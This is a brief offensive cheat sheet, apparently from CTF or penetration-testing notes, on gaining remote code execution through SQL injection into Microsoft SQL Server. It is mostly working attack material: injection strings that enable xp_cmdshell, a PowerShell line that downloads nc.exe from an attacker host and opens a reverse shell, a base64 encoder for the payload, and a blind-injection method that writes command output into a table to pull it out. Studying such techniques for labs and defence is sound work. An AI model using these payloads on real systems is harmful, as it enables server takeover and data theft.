# Remote Code Execution

## 1. Concept

As sa, or a user with the required privileges, MSSQL can run OS commands via xp_cmdshell.

---

## 2. Verify Privileges

```sql
IS_SRVROLEMEMBER('sysadmin');             -- 1 = we are sysadmin
maria' AND IS_SRVROLEMEMBER('sysadmin')=1;--
```

---

## 3. Enable xp_cmdshell

Disabled by default. Enable advanced options first, then xp_cmdshell.

```sql
;EXEC sp_configure 'show advanced options','1';RECONFIGURE;--
;EXEC sp_configure 'xp_cmdshell','1';RECONFIGURE;--
```

Test it by pinging yourself (watch with sudo tcpdump -i tun0 icmp).

```sql
;EXEC xp_cmdshell 'ping /n 4 <ATTACKER_IP>';--
```

---

## 4. Reverse Shell

Host nc.exe, encode a PowerShell payload, and execute it.

```powershell
(new-object net.webclient).downloadfile("http://<ATTACKER_IP>/nc.exe","c:\windows\tasks\nc.exe");
c:\windows\tasks\nc.exe -nv <ATTACKER_IP> 9999 -e c:\windows\system32\cmd.exe;
```

Encode to UTF-16LE then base64 (no external tools needed).

```bash
python3 -c 'import base64; print(base64.b64encode((r"""PAYLOAD""").encode("utf-16-le")).decode())'
```

Run it via xp_cmdshell.

```sql
exec xp_cmdshell 'powershell -exec bypass -enc <BASE64>';
```

---

## 5. Blind RCE Without a Shell

When the injection is blind, xp_cmdshell output is not returned. Capture it into a persistent real table and exfiltrate it through the same oracle.

```sql
';IF OBJECT_ID('dbo.pwn') IS NOT NULL DROP TABLE dbo.pwn;
CREATE TABLE dbo.pwn(id INT IDENTITY PRIMARY KEY, line NVARCHAR(MAX));
INSERT INTO dbo.pwn(line) EXEC xp_cmdshell 'type C:\flag.txt';--
```

Then read SELECT TOP 1 line FROM dbo.pwn WHERE line IS NOT NULL with the dumpString oracle. A global temp table (##pwn) is dropped between connections, so use a real table.
